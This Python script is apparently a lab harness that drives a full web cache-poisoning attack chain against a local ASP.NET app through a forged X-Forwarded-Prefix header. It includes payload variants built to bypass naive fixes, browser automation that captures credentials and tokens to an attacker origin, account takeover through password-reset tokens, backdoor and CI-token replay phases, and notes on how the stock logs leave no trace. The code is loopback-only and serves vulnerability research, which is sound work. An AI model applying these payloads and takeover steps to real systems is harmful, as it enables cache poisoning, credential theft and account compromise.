#!/usr/bin/env python3
"""CELL-W16 round-3 chain arms (inert, loopback only). Invoked by arms-r3.sh.

Phases:
  variants        header-variant matrix through the stock edge / naive-fix / strong-fix
                  instances + new URL-generation consumers (RouteUrl/LinkGenerator/
                  RedirectToPage/RedirectToRoute/JSON) + HTTP/2 transport arm.
  variants_browser real-browser variant arms (stock app, naive fix, strong fix, h2).
  carrier         one-factor shared-cache carrier: clean-populate vs hostile-populate,
                  poison one key, multi-key poison, Vary/combined-log anti-forensics.
  controls        benign / one-factor / untrusted peer / managed prefix / two-hop chain.
  fleet           browser fleet (Chrome x4 + Firefox x2 + WebKit x1) from one poison,
                  six principals / three tenants / three engines; takeover readbacks;
                  API-key second-service replay.
  downstream      replay each captured CI deploy token from outside the browser against a
                  separate CI process -> registry process -> deployer execution (per-hop).
  post_restart    after the rolling fixed-build update: poisoned cache still executes the
                  cached attacker script with the victim's post-restart session; attacker
                  app-state (backdoor admin, API key, CI token) survives.
  post_purge      after cache purge + full fixed rollout: carrier gone, fresh poison fails,
                  fleet negative control zero; stale attacker credentials still valid
                  (honest remediation boundary).
  scale           arithmetic from the measured constants (labelled ARITHMETIC, not measured).

Canaries only; loopback only; nothing external is contacted.
"""
import hashlib
import http.cookiejar
import json
import os
import re
import shutil
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

from selenium import webdriver
from selenium.webdriver.chrome.options import Options as ChromeOptions
from selenium.webdriver.chrome.service import Service as ChromeService
from selenium.webdriver.common.by import By
from selenium.webdriver.firefox.options import Options as FirefoxOptions
from selenium.webdriver.support.ui import WebDriverWait

ROOT = os.path.dirname(os.path.abspath(__file__))
STATE = os.path.join(ROOT, "state")
HOSTILE = "//127.0.0.1:5399"
ATTACKER = "http://127.0.0.1:5399"
API = "http://127.0.0.1:5311"
REPLICA2 = "http://127.0.0.1:5314"
REPLICA3 = "http://127.0.0.1:5315"
UNTRUSTED = "http://127.0.0.1:5312"
NAIVE = "http://127.0.0.1:5313"
STRONG = "http://127.0.0.1:5316"
ECHO = "http://127.0.0.1:5320"
API_SERVICE = "http://127.0.0.1:5330"
LB = "http://127.0.0.1:5380"
EDGE = "http://127.0.0.1:8080"
EDGE_MANAGED = "http://127.0.0.1:8081"
EDGE_CACHE = "http://127.0.0.1:8082"
ORIGIN_CACHE = "http://127.0.0.1:8086"
EDGE_UNTRUSTED = "http://127.0.0.1:8083"
EDGE_NAIVE = "http://127.0.0.1:8084"
EDGE_ECHO = "http://127.0.0.1:8085"
CHAIN_EDGE = "http://127.0.0.1:8088"
CHAIN_2HOP = "http://127.0.0.1:8091"
EDGE_STRONG = "http://127.0.0.1:8094"
EDGE_H2 = "https://127.0.0.1:8443"
CI = "http://127.0.0.1:5401"
REGISTRY = "http://127.0.0.1:5402"
DEPLOYER = "http://127.0.0.1:5403"
ATTACKER_EMAIL = "attacker@inert.example"
CACHE_TTL_S = 600

# Header variants measured this round. `raw` is sent on the wire; the app decodes it via
# PathString.FromUriComponent before URL generation. "expect_authority" is the round-3
# hypothesis to be checked by the browser arm (not assumed): V1 //host, V2 decoded /\host,
# V3 decoded //host via %2F, V4 decoded /<TAB>/host (browsers strip TAB in URLs),
# V5 double-encoded (path, not authority), V6 extra leading slashes (browser ignores them),
# V7 no leading slash (middleware rejects).
VARIANTS = [
    {"id": "V1", "raw": "//127.0.0.1:5399", "desc": "double-slash authority reference",
     "fix_naive_rejects": True, "expect_authority": True, "raw_in_action": True},
    {"id": "V2", "raw": "/%5C127.0.0.1:5399", "desc": "encoded backslash: decodes to /\\host and is raw in Url.Content",
     "fix_naive_rejects": False, "expect_authority": True, "raw_in_action": False},
    {"id": "V3", "raw": "/%2F%2F127.0.0.1:5399", "desc": "encoded double-slash: stays percent-encoded (path, not authority)",
     "fix_naive_rejects": False, "expect_authority": False, "raw_in_action": False},
    {"id": "V4", "raw": "/%09/127.0.0.1:5399", "desc": "encoded TAB: decodes to /<TAB>/host, raw in Url.Content, browsers strip TAB",
     "fix_naive_rejects": False, "expect_authority": True, "raw_in_action": False},
    {"id": "V5", "raw": "/%252F%252F127.0.0.1:5399", "desc": "double-encoded double-slash (stays a path)",
     "fix_naive_rejects": False, "expect_authority": False, "raw_in_action": False},
    {"id": "V6", "raw": "///127.0.0.1:5399", "desc": "extra leading slashes: browser URL parser ignores them (authority)",
     "fix_naive_rejects": True, "expect_authority": True, "raw_in_action": True},
    {"id": "V7", "raw": "127.0.0.1:5399", "desc": "no leading slash (middleware rejects)",
     "fix_naive_rejects": False, "expect_authority": False, "raw_in_action": False},
]

PRINCIPALS = {
    "victim": {"password": "INERT-CANARY-PASSWORD-123", "role": "member", "tenant": "TENANT-A",
               "account": "ACME-ACCT-8801", "new_password": "INERT-ATTACKER-SET-PASSWORD-VIC-R3"},
    "auditor": {"password": "INERT-CANARY-PASSWORD-456", "role": "auditor", "tenant": "TENANT-A",
                "account": "ACME-ACCT-9902", "new_password": "INERT-ATTACKER-SET-PASSWORD-AUD-R3"},
    "operator": {"password": "INERT-CANARY-PASSWORD-OPER", "role": "operator", "tenant": "TENANT-B",
                 "account": "ACME-ACCT-7703", "new_password": "INERT-ATTACKER-SET-PASSWORD-OPR-R3"},
    "admin": {"password": "INERT-CANARY-PASSWORD-ADM", "role": "admin", "tenant": "TENANT-A",
              "account": "ACME-ACCT-0001", "new_password": "INERT-ATTACKER-SET-PASSWORD-ADM-R3"},
    "analyst": {"password": "INERT-CANARY-PASSWORD-ANA", "role": "member", "tenant": "TENANT-C",
                "account": "ACME-ACCT-6602", "new_password": "INERT-ATTACKER-SET-PASSWORD-ANA-R3"},
    "dba": {"password": "INERT-CANARY-PASSWORD-DBA", "role": "operator", "tenant": "TENANT-B",
            "account": "ACME-ACCT-5512", "new_password": "INERT-ATTACKER-SET-PASSWORD-DBA-R3"},
}
BACKDOOR_USER = "svc-canary-backup3"
BACKDOOR_PASSWORD = "INERT-CANARY-BACKDOOR-3-778899"
KEYS_FILE = os.path.join(ROOT, "api-keys-r3.json")


def log(key, value=""):
    print("R3_%s=%s" % (key, value), flush=True)


def log_json(key, obj):
    log(key, json.dumps(obj, sort_keys=True))


# ---------------------------------------------------------------- http helpers


def http_get(url, timeout=10, headers=None):
    req = urllib.request.Request(url, headers=headers or {})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.status, r.read().decode("utf-8", "replace"), dict(r.headers)


def http_post_form(url, fields, timeout=15, headers=None):
    data = urllib.parse.urlencode(fields).encode()
    h = {"Content-Type": "application/x-www-form-urlencoded"}
    h.update(headers or {})
    req = urllib.request.Request(url, data=data, headers=h)
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.status, r.read().decode("utf-8", "replace"), dict(r.headers)


def http_post_json(url, obj, timeout=60, headers=None):
    h = {"Content-Type": "application/json"}
    h.update(headers or {})
    req = urllib.request.Request(url, data=json.dumps(obj).encode(), headers=h, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def no_redirect_get(url, headers=None, timeout=10):
    class NR(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *a, **k):
            return None
    op = urllib.request.build_opener(NR)
    req = urllib.request.Request(url, headers=headers or {})
    try:
        with op.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), dict(e.headers)


def attacker_summary():
    try:
        _, body, _ = http_get(ATTACKER + "/summary", timeout=5)
        return json.loads(body)
    except Exception as e:
        return {"error": repr(e), "counts": {}, "exfils": [], "logins": []}


def attacker_counts():
    return attacker_summary().get("counts", {})


def journal_text():
    try:
        _, body, _ = http_get(API + "/api/journal", timeout=5)
        return body
    except Exception:
        return ""


def wait_journal(pattern, timeout=30):
    deadline = time.time() + timeout
    text = journal_text()
    while time.time() < deadline:
        text = journal_text()
        if re.search(pattern, text):
            return text
        time.sleep(0.5)
    return text


def service_journal(url):
    try:
        _, body, _ = http_get(url + "/journal", timeout=5)
        return body
    except Exception as e:
        return "JOURNAL_ERROR=%r" % (e,)


def wait_health(url, timeout=120, body="ok"):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            _, text, _ = http_get(url + "/health", timeout=2)
            if body is None or text.strip() == body:
                return True
        except Exception:
            pass
        time.sleep(1)
    return False


# ---------------------------------------------------------------- browser helpers


def chrome_binary():
    for cand in (os.environ.get("CHROME_BIN"), "/usr/bin/google-chrome",
                 "/usr/bin/google-chrome-stable",
                 "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
                 r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                 shutil.which("google-chrome"), shutil.which("chrome")):
        if cand and os.path.exists(cand):
            return cand
    return None


def chromedriver_path():
    for cand in (os.environ.get("CHROMEDRIVER"), "/usr/bin/chromedriver", "/usr/local/bin/chromedriver",
                 "/opt/homebrew/bin/chromedriver", shutil.which("chromedriver")):
        if cand and os.path.exists(cand):
            return cand
    return None


def new_chrome(profile_dir=None, insecure=False, page_load=(40, 40)):
    opts = ChromeOptions()
    binary = chrome_binary()
    if binary:
        opts.binary_location = binary
    args = ["--headless=new", "--disable-gpu", "--disable-dev-shm-usage",
            "--window-size=1280,900", "--no-first-run", "--disable-extensions",
            "--disable-background-networking", "--disable-features=Translate,OptimizationHints"]
    if insecure:
        args.append("--ignore-certificate-errors")
        opts.accept_insecure_certs = True
    if os.name != "nt":
        args += ["--no-sandbox", "--disable-setuid-sandbox"]
    if profile_dir:
        args.append("--user-data-dir=%s" % profile_dir)
    for a in args:
        opts.add_argument(a)
    dp = chromedriver_path()
    driver = webdriver.Chrome(service=ChromeService(dp), options=opts) if dp else webdriver.Chrome(options=opts)
    driver.execute_cdp_cmd("Network.enable", {})
    driver.execute_cdp_cmd("Network.setCacheDisabled", {"cacheDisabled": True})
    driver.set_page_load_timeout(page_load[0])
    driver.set_script_timeout(page_load[1])
    return driver


def firefox_binary():
    for cand in (os.environ.get("FIREFOX_BIN"), shutil.which("firefox"), "/usr/bin/firefox",
                 "/snap/bin/firefox", "/opt/firefox/firefox",
                 "/Applications/Firefox.app/Contents/MacOS/firefox",
                 r"C:\Program Files\Mozilla Firefox\firefox.exe"):
        if cand and os.path.exists(cand):
            return cand
    return None


def new_firefox():
    binary = firefox_binary()
    if not binary:
        raise RuntimeError("firefox binary not present")
    opts = FirefoxOptions()
    opts.binary_location = binary
    opts.add_argument("-headless")
    opts.set_preference("network.proxy.type", 0)
    opts.page_load_strategy = "eager"
    driver = webdriver.Firefox(options=opts)
    driver.set_page_load_timeout(40)
    driver.set_script_timeout(40)
    return driver


def playwright_available():
    try:
        import playwright.sync_api  # noqa: F401
        return True
    except Exception:
        return False


def webkit_victim(edge_url, user, password, wait_s=30):
    """WebKit (Safari-engine family) victim: clean login through the cache edge, then the
    already-poisoned URL; the cached page loads attacker script in the app origin."""
    from playwright.sync_api import sync_playwright
    result = {"engine": "webkit", "user": user, "ok": False}
    with sync_playwright() as p:
        browser = p.webkit.launch()
        ctx = browser.new_context(ignore_https_errors=True, extra_http_headers={})
        page = ctx.new_page()
        try:
            page.goto(edge_url + "/Account/Login", timeout=30000)
            page.fill("#username", user)
            page.fill("#password", password)
            page.click("#signin")
            page.wait_for_url(re.compile(r"/Portal"), timeout=25000)
            result["login_ok"] = True
            page.goto(edge_url + "/", timeout=30000)
            result["page_url"] = page.url
            result["script_src"] = page.evaluate(
                "(function(){ var s=document.querySelectorAll('script[src]'); for (var i=0;i<s.length;i++){ if (s[i].src.indexOf('5399')>=0) return s[i].src; } return null; })()")
            page.wait_for_timeout(4000)
            result["ok"] = True
        except Exception as e:
            result["error"] = repr(e)[:400]
        finally:
            try:
                ctx.close()
                browser.close()
            except Exception:
                pass
    return result


def fill_login(driver, user, password):
    driver.find_element(By.ID, "username").send_keys(user)
    driver.find_element(By.ID, "password").send_keys(password)
    driver.find_element(By.ID, "signin").click()


def login(driver, base, user, password):
    driver.get(base + "/Account/Login")
    fill_login(driver, user, password)
    try:
        WebDriverWait(driver, 25).until(lambda d: "/Portal" in (d.current_url or ""))
        return {"user": user, "url": driver.current_url, "ok": True}
    except Exception as e:
        return {"user": user, "url": driver.current_url, "ok": False, "error": repr(e)[:160]}


def js(driver, script):
    return driver.execute_script(script)


def login_any(driver, base, user, timeout=25):
    """Log in with the attacker-set password if the takeover ran, else the seeded password."""
    for pw in (PRINCIPALS[user]["new_password"], PRINCIPALS[user]["password"]):
        try:
            driver.get(base + "/Account/Login")
            fill_login(driver, user, pw)
            WebDriverWait(driver, timeout).until(lambda d: "/Portal" in (d.current_url or ""))
            return True
        except Exception:
            continue
    return False


def http_login(user, password, base=API):
    """Scripted-client login with the app's antiforgery token (Login POST validates it)."""
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    try:
        page = op.open(base + "/Account/Login", timeout=10).read().decode("utf-8", "replace")
        m = re.search(r'name="__RequestVerificationToken"[^>]*value="([^"]+)"', page)
        if not m:
            return None, "no-token"
        data = urllib.parse.urlencode({"username": user, "password": password,
                                       "__RequestVerificationToken": m.group(1)}).encode()
        r = op.open(urllib.request.Request(base + "/Account/Login", data=data,
                                           headers={"Content-Type": "application/x-www-form-urlencoded"}),
                    timeout=15)
        return op, r.geturl()
    except Exception as e:
        return None, repr(e)[:200]


def wait_exfil(user=None, ua=None, min_index=0, timeout=45):
    deadline = time.time() + timeout
    while time.time() < deadline:
        summary = attacker_summary()
        for e in (summary.get("exfils") or [])[min_index:]:
            if user and e.get("exfil_user") != user:
                continue
            if ua and e.get("exfil_ua_family") != ua:
                continue
            return e
        time.sleep(0.5)
    return None


def wait_login_count(before, timeout=30):
    deadline = time.time() + timeout
    while time.time() < deadline:
        summary = attacker_summary()
        if len(summary.get("logins") or []) > before:
            return summary
        time.sleep(0.4)
    return attacker_summary()


# ---------------------------------------------------------------- readbacks


def read_urls(base, headers=None):
    try:
        status, body, hdrs = http_get(base + "/urls", timeout=15, headers=headers)
        out = {"status": status, "replica": hdrs.get("X-Replica"),
               "proto": hdrs.get("X-Lb-Tier")}
        for ln in body.splitlines():
            if "=" in ln:
                k, v = ln.split("=", 1)
                out[k.strip()] = v.strip()
        return out
    except urllib.error.HTTPError as e:
        return {"error": "HTTP %s" % e.code}
    except Exception as e:
        return {"error": repr(e)}


def read_links(base, headers=None):
    try:
        status, body, hdrs = http_get(base + "/api/links", timeout=15, headers=headers)
        return {"status": status, "replica": hdrs.get("X-Replica"), "json": json.loads(body)}
    except Exception as e:
        return {"error": repr(e)}


def cache_fetch(url, headers=None):
    try:
        status, body, hdrs = http_get(url, timeout=15, headers=headers)
        return {"status": status, "cache": hdrs.get("X-Cache-Status"),
                "origin_cache": hdrs.get("X-Origin-Cache-Status"),
                "cache_control": hdrs.get("Cache-Control"), "vary": hdrs.get("Vary"),
                "replica": hdrs.get("X-Replica"), "len": len(body),
                "sha256": hashlib.sha256(body.encode()).hexdigest(),
                "hostile": HOSTILE in body,
                "attacker_script": "//127.0.0.1:5399/js/portal.js" in body,
                "body_head": body[:300].replace("\n", " ")}
    except urllib.error.HTTPError as e:
        return {"error": "HTTP %s" % e.code}
    except Exception as e:
        return {"error": repr(e)}


# ---------------------------------------------------------------- phase: variants


def phase_variants():
    log("PHASE", "variants")
    for v in VARIANTS:
        h = {"X-Forwarded-Prefix": v["raw"]}
        direct = read_urls(API, h)
        edge = read_urls(EDGE, h)
        naive = read_urls(EDGE_NAIVE, h)
        strong = read_urls(EDGE_STRONG, h)
        links = read_links(EDGE, h)
        log_json("VARIANT_%s" % v["id"], {
            "raw": v["raw"], "desc": v["desc"],
            "trusted_PathBase": direct.get("PathBase"), "trusted_Content": direct.get("Content"),
            "edge_PathBase": edge.get("PathBase"), "edge_Action": edge.get("Action"),
            "naive_fix_PathBase": naive.get("PathBase"), "naive_fix_Content": naive.get("Content"),
            "strong_fix_PathBase": strong.get("PathBase"), "strong_fix_Content": strong.get("Content"),
            "json_consumer": links.get("json"),
        })
    # new consumer sinks (V1): RouteUrl / LinkGenerator / RedirectToPage / RedirectToRoute
    host = {"X-Forwarded-Prefix": VARIANTS[0]["raw"]}
    direct = read_urls(EDGE, host)
    log_json("CONSUMERS_V1", {k: direct.get(k) for k in
                              ("PathBase", "Content", "Action", "Page", "RouteUrl",
                               "LinkGeneratorPath", "RedirectTo", "ActionLink")})
    for path, name in (("/gopage", "REDIRECT_TO_PAGE"), ("/goroute", "REDIRECT_TO_ROUTE"),
                       ("/go", "REDIRECT_TO_ACTION")):
        status, body, hdrs = no_redirect_get(EDGE + path, headers=host)
        log("%s=%s Location=%s" % (name, status, hdrs.get("Location")))
    # serviced-sibling consumer vs raw URL consumer in the same response (unchanged control)
    sibling = {"X-Forwarded-Prefix": "/app%3Bfoo"}
    try:
        req = urllib.request.Request(EDGE + "/signin", headers=sibling)
        with urllib.request.urlopen(req, timeout=10) as r:
            sc = r.headers.get("Set-Cookie")
        _, urls_body, _ = http_get(EDGE + "/urls", headers=sibling)
        content = [ln for ln in urls_body.splitlines() if ln.startswith("Content=")]
        log_json("SERVICED_SIBLING", {"set_cookie_path_escaped": bool(sc and "path=/app%3Bfoo" in sc),
                                      "raw_url_consumer": content[0] if content else None})
    except Exception as e:
        log("SERVICED_SIBLING_ERROR", repr(e))
    # HTTP/2 transport arm: curl negotiates h2 to the TLS edge; then the nginx log receipt.
    try:
        out = subprocess.run(
            ["curl", "-sk", "--http2", "-D", "-", "-o", "/dev/null",
             "-H", "X-Forwarded-Prefix: " + VARIANTS[0]["raw"], EDGE_H2 + "/urls"],
            capture_output=True, text=True, timeout=30)
        head = (out.stdout or "")[:600]
        log("H2_CURL_STATUS", "h2" if "HTTP/2" in head else "not-h2")
        log("H2_CURL_HEAD_JSON", json.dumps(head.splitlines()[:6]))
    except Exception as e:
        log("H2_CURL_ERROR", repr(e))
    try:
        _, body, _ = http_get(EDGE + "/urls", timeout=10)
        log("VARY_ON_LANDING", "checked-in-carrier-phase")
    except Exception:
        pass


def variant_browser_arm(edge, variant, insecure=False, user="victim"):
    """Real browser, two consumers measured per variant:
      (a) the framework-rendered FORM action (Url.Action family) -- if the browser resolves it
          to the attacker authority, the browser submits the app's own credentials + antiforgery
          token and the inert attacker origin records them;
      (b) the Url.Content family (script src / link href / img src / iframe src / raw form
          action / media src) on the landing page -- if the script src resolves to the attacker
          authority, the attacker-hosted script executes in the application origin and exfiltrates
          the authenticated session readback.
    """
    before_exfils = len(attacker_summary().get("exfils") or [])
    before_logins = len(attacker_summary().get("logins") or [])
    out = {"variant": variant["id"], "raw": variant["raw"], "edge": edge}
    driver = new_chrome(insecure=insecure)
    try:
        driver.execute_cdp_cmd("Network.setExtraHTTPHeaders",
                               {"headers": {"X-Forwarded-Prefix": variant["raw"]}})
        # (a) form action consumer on the login page
        driver.get(edge + "/Account/Login")
        out["form_action_attr"] = js(driver, "return document.getElementById('loginForm').getAttribute('action')")
        out["form_action_prop"] = js(driver, "return document.getElementById('loginForm').action")
        out["login_page_script_src_prop"] = js(
            driver, "var s=document.querySelectorAll('script[src]'); for (var i=0;i<s.length;i++){ if (s[i].src.indexOf('5399')>=0) return s[i].src; } return null;")
        try:
            pu = urllib.parse.urlsplit(out.get("form_action_prop") or "")
            form_to_attacker = (pu.hostname == "127.0.0.1" and pu.port == 5399)
        except Exception:
            form_to_attacker = False
        out["form_resolved_to_attacker"] = form_to_attacker
        if form_to_attacker:
            driver.find_element(By.ID, "username").send_keys(user)
            driver.find_element(By.ID, "password").send_keys("INERT-CANARY-PASSWORD-123")
            try:
                driver.find_element(By.ID, "signin").click()
                time.sleep(1.2)
            except Exception:
                pass
            out["url_after_submit"] = driver.current_url
        summary = attacker_summary()
        logins = (summary.get("logins") or [])[before_logins:]
        if logins:
            e = logins[-1]
            dom_token = js(driver, "return (document.querySelector('input[name=__RequestVerificationToken]')||{}).value||null")
            out.update({"credential_capture": True, "captured_username": e.get("username"),
                        "captured_token_len": e.get("token_len"), "captured_body_len": e.get("body_len"),
                        "token_hash_match": bool(dom_token) and hashlib.sha256(dom_token.encode()).hexdigest() == e.get("token_sha256")})
        else:
            out["credential_capture"] = False
        # (b) Url.Content sinks on the landing page
        driver.get(edge + "/")
        out["landing_script_src_prop"] = js(
            driver, "var s=document.querySelectorAll('script[src]'); for (var i=0;i<s.length;i++){ if (s[i].src.indexOf('5399')>=0) return s[i].src; } return null;")
        out["landing_img_src_prop"] = js(driver, "return (document.getElementById('logo')||{}).src||null")
        out["landing_iframe_src_prop"] = js(driver, "return (document.getElementById('supportFrame')||{}).src||null")
        out["landing_legacy_form_action_prop"] = js(driver, "return (document.getElementById('legacyForm')||{}).action||null")
        out["landing_alt_formaction_prop"] = js(driver, "return (document.getElementById('altSubmit')||{}).formAction||null")
        out["landing_video_poster_prop"] = js(driver, "return (document.getElementById('clip')||{}).poster||null")
        deadline = time.time() + 25
        exfil = None
        while time.time() < deadline:
            ex = (attacker_summary().get("exfils") or [])[before_exfils:]
            if ex:
                exfil = ex[-1]
                break
            time.sleep(0.7)
        out["in_origin_script_exec"] = bool(exfil)
        out["in_origin_engine"] = ((exfil or {}).get("exfil_ua_family")) if exfil else None
        out["in_origin_user"] = ((exfil or {}).get("exfil_user")) if exfil else None
        out["in_origin_js_canary"] = (((exfil or {}).get("payload") or {}).get("jsCanary")) if exfil else None
    except Exception as e:
        out["error"] = repr(e)[:300]
    finally:
        try:
            driver.quit()
        except Exception:
            pass
    return out


def phase_variants_browser():
    log("PHASE", "variants_browser")
    # Stock shipped consumer set: V1/V6 reach the form-action consumer; V2/V4 are escaped by
    # Url.Action but remain raw in Url.Content, so the attacker-hosted script still executes in
    # the app origin from the landing page. V3/V5 stay paths (measured negatives).
    for vid in ("V1", "V2", "V3", "V4", "V5", "V6"):
        v = [x for x in VARIANTS if x["id"] == vid][0]
        log_json("BROWSER_%s_STOCK" % vid, variant_browser_arm(EDGE, v))
    # reverse/recovery in one browser: header removed, the same page becomes app-local again.
    try:
        driver = new_chrome()
        driver.execute_cdp_cmd("Network.setExtraHTTPHeaders",
                               {"headers": {"X-Forwarded-Prefix": VARIANTS[0]["raw"]}})
        driver.get(EDGE + "/Account/Login")
        hostile = js(driver, "return document.getElementById('loginForm').action")
        driver.execute_cdp_cmd("Network.setExtraHTTPHeaders", {"headers": {}})
        driver.get(EDGE + "/Account/Login")
        recovered = js(driver, "return document.getElementById('loginForm').action")
        log_json("RECOVERY", {"hostile": hostile, "recovered": recovered,
                              "delta_gone": "5399" not in (recovered or "")})
        driver.quit()
    except Exception as e:
        log("RECOVERY_ERROR", repr(e))
    # Naive fix (public-guidance-shaped: reject a decoded "//" prefix): the backslash/TAB
    # Content-path variants still resolve to the attacker authority in the browser.
    for vid in ("V1", "V2", "V4"):
        v = [x for x in VARIANTS if x["id"] == vid][0]
        log_json("BROWSER_%s_NAIVE_FIX" % vid, variant_browser_arm(EDGE_NAIVE, v))
    # Strong fix (browser-normalising authority check) must break every variant.
    for vid in ("V1", "V2", "V4"):
        v = [x for x in VARIANTS if x["id"] == vid][0]
        log_json("BROWSER_%s_STRONG_FIX" % vid, variant_browser_arm(EDGE_STRONG, v))
    # HTTP/2 transport arm: same hostile header over TLS/h2 -> DOM authority + credential capture.
    log_json("BROWSER_V1_H2", variant_browser_arm(EDGE_H2, VARIANTS[0], insecure=True))


# ---------------------------------------------------------------- phase: carrier


def phase_carrier():
    log("PHASE", "carrier")
    # one-factor: the poisoning is a function of the request that populated the cache key.
    clean = cache_fetch(EDGE_CACHE + "/news?k=1")
    log_json("CARRIER_CLEAN_POPULATE", clean)
    hostile_on_clean = cache_fetch(EDGE_CACHE + "/news?k=1",
                                   {"X-Forwarded-Prefix": VARIANTS[0]["raw"]})
    log_json("CARRIER_HOSTILE_ON_CLEAN_ENTRY", hostile_on_clean)
    log("CACHE_ONEFACTOR_CLEAN", "yes" if not hostile_on_clean.get("hostile") else "no")
    # main poison: one attacker request through edge -> origin tier -> LB -> replica.
    poison = cache_fetch(EDGE_CACHE + "/", {"X-Forwarded-Prefix": VARIANTS[0]["raw"]})
    log_json("CARRIER_POISON", poison)
    victim = cache_fetch(EDGE_CACHE + "/")
    log_json("CARRIER_VICTIM_NOHEADER", victim)
    origin_poison = cache_fetch(ORIGIN_CACHE + "/", {"X-Forwarded-Prefix": VARIANTS[0]["raw"]})
    origin_victim = cache_fetch(ORIGIN_CACHE + "/")
    log_json("CARRIER_ORIGIN_TIER", {"poison": origin_poison, "victim": origin_victim})
    log("CACHE_NO_VARY", "yes" if victim.get("vary") is None else "no")
    log("CACHE_TWO_TIER_POISON", "yes" if poison.get("cache") == "MISS" and victim.get("cache") == "HIT"
        and victim.get("hostile") and origin_victim.get("hostile") else "no")
    # multi-key poison: the attacker is not limited to one URL; a targeted purge must cover all.
    keys = ["/news", "/?ref=r3", "/?utm=r3"]
    receipts = []
    for k in keys:
        receipts.append({"key": k, "poison": cache_fetch(EDGE_CACHE + k, {"X-Forwarded-Prefix": VARIANTS[0]["raw"]}),
                         "victim": cache_fetch(EDGE_CACHE + k)})
    log_json("CARRIER_MULTIKEY", receipts)
    log("CACHE_MULTIKEY_HOSTILE_KEYS", sum(1 for r in receipts if r["victim"].get("hostile")))
    # anti-forensics: stock combined access log line for the poison request has no header trace.
    try:
        with open(os.path.join(ROOT, "nginx-stock-combined.log")) as f:
            lines = f.read().splitlines()
        recent = lines[-40:]
        log("FORENSIC_STOCK_LOG_LINES", len(lines))
        log("FORENSIC_STOCK_LOG_HAS_HEADER", "yes" if any("5399" in ln for ln in recent) else "no")
        log_json("FORENSIC_STOCK_LOG_LAST", recent[-3:])
    except Exception as e:
        log("FORENSIC_STOCK_LOG_ERROR", repr(e))
    try:
        applog = ""
        for name in ("app-1.log", "app-2.log", "app-3.log"):
            p = os.path.join(ROOT, name)
            if os.path.isfile(p):
                applog += open(p, errors="replace").read()
        log("FORENSIC_APP_LOG_HOSTILE_HITS", len(re.findall(r"5399", applog)))
    except Exception as e:
        log("FORENSIC_APP_LOG_ERROR", repr(e))
    # cache object on disk is the only durable artefact (post-hoc forensics need cache access)
    try:
        hits = 0
        for dirpath, _, files in os.walk(os.path.join(ROOT, "cache")):
            for fn in files:
                with open(os.path.join(dirpath, fn), "rb") as fh:
                    if b"//127.0.0.1:5399" in fh.read():
                        hits += 1
        log("FORENSIC_CACHE_OBJECTS_WITH_HOSTILE", hits)
    except Exception as e:
        log("FORENSIC_CACHE_ERROR", repr(e))


# ---------------------------------------------------------------- phase: controls


def phase_controls():
    log("PHASE", "controls")
    base_direct = read_urls(API)
    base_edge = read_urls(EDGE)
    log_json("CONTROL_BENIGN", {"direct": base_direct.get("Content"),
                                "edge": base_edge.get("Content"),
                                "local": all("5399" not in (v or "") for v in
                                             (base_direct.get("Content"), base_edge.get("Content"))) })
    managed = read_urls(EDGE, {"X-Forwarded-Prefix": "/portal"})
    hostile = read_urls(EDGE, {"X-Forwarded-Prefix": VARIANTS[0]["raw"]})
    log_json("CONTROL_ONEFACTOR", {"managed_PathBase": managed.get("PathBase"),
                                   "managed_Content": managed.get("Content"),
                                   "hostile_PathBase": hostile.get("PathBase"),
                                   "hostile_Content": hostile.get("Content")})
    untrusted = read_urls(EDGE_UNTRUSTED, {"X-Forwarded-Prefix": VARIANTS[0]["raw"]})
    log_json("CONTROL_UNTRUSTED_PEER", {"PathBase": untrusted.get("PathBase"),
                                        "Content": untrusted.get("Content"),
                                        "safe": "5399" not in (untrusted.get("Content") or "")})
    managed_edge = read_urls(EDGE_MANAGED, {"X-Forwarded-Prefix": VARIANTS[0]["raw"]})
    log_json("CONTROL_PROXY_OWNED_PREFIX", {"PathBase": managed_edge.get("PathBase"),
                                            "Content": managed_edge.get("Content"),
                                            "safe": "5399" not in (managed_edge.get("Content") or "")})
    chain = read_urls(CHAIN_EDGE, {"X-Forwarded-Prefix": VARIANTS[0]["raw"]})
    log_json("CONTROL_CHAIN_MANAGED_INNER", {"PathBase": chain.get("PathBase"),
                                             "Content": chain.get("Content"),
                                             "safe": "5399" not in (chain.get("Content") or "")})
    passthrough = http_get(CHAIN_2HOP + "/headers", headers={"X-Forwarded-Prefix": VARIANTS[0]["raw"]})
    xfp = [ln for ln in passthrough[1].splitlines() if ln.startswith("X-Forwarded-Prefix=")]
    log_json("CONTROL_PROXY_PASSTHROUGH", {"echo": xfp[0] if xfp else None})
    # load-balancer tier: round-robin receipt across replicas
    seen = []
    for _ in range(6):
        r = read_urls(LB)
        seen.append(r.get("replica"))
    log_json("CONTROL_LB_ROUNDROBIN", seen)
    # JSON consumer shape
    j = read_links(EDGE, {"X-Forwarded-Prefix": VARIANTS[0]["raw"]})
    log_json("CONTROL_JSON_CONSUMER", j)


# ---------------------------------------------------------------- phase: fleet


def _takeover_from_journal(principal, exfil):
    """Complete the takeover the in-origin script started: read the reset token from the app's
    lab mailbox stand-in (journal) and reset the account, then authenticate from outside."""
    out = {"user": principal, "exfil": bool(exfil)}
    token = None
    deadline = time.time() + 30
    while time.time() < deadline:
        text = journal_text()
        hits = re.findall(r"RESET_TOKEN_ISSUED user=%s mail_to=\S+ token=([0-9a-f]+)" % principal, text)
        if hits:
            token = hits[-1]
            break
        time.sleep(0.7)
    if not token:
        out["reset"] = "no-token"
        return out
    try:
        s, body, _ = http_post_form(API + "/Account/ResetPassword",
                                    {"token": token, "newPassword": PRINCIPALS[principal]["new_password"]})
        out["reset"] = body.strip()
    except Exception as e:
        out["reset"] = "error:%r" % (e,)
        return out
    # Attacker session from a fresh client (no hostile header); the login POST is token-protected.
